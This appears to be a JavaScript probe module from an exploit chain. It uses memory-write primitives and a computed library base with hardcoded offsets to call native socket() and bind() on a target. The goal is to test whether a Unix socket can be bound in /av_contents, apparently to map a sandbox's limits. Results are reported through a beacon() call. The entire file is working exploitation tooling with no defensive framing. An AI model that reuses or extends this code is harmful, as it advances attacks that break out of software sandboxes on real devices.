// probe257 — AF_UNIX bind gate on /av_contents.
// Same gate test as probe253, different directory. /system_tmp gave EACCES
// (bind allowed, dir not writable); /av_contents is the next candidate.
const P257_PATH = '/av_contents/p257_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P257_fd = -1, P257_bind = -2;

function P257_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P257_sa(path) {
  const p = malloc(2 + path.length + 1);
  write8(p, 2 + path.length + 1);
  write8(p + 1, 1);
  for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
  write8(p + 2 + path.length, 0);
  return { p, len: 2 + path.length + 1 };
}
function poc_prepare() {
  globalThis.P257_SA = P257_sa(P257_PATH);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: S(0x1bb10), args: [1, 1, 0], tag: 'srv' }, // socket(97)
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P257_prev(1);
  P257_fd = fdN === null ? -1 : Number(fdN);
  const sa = globalThis.P257_SA;
  return [
    { address: S(0x1d210), args: [P257_fd, sa.p, sa.len], tag: 'bind' }, // bind(104)
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const v = globalThis.POC_PREV;
  if (v && v[1] !== null && v[1] !== undefined) P257_bind = Number(BigInt.asIntN(64, v[1]));
  beacon('P257', `path=${P257_PATH}|fd=${P257_fd}|bind=${P257_bind}`);
}
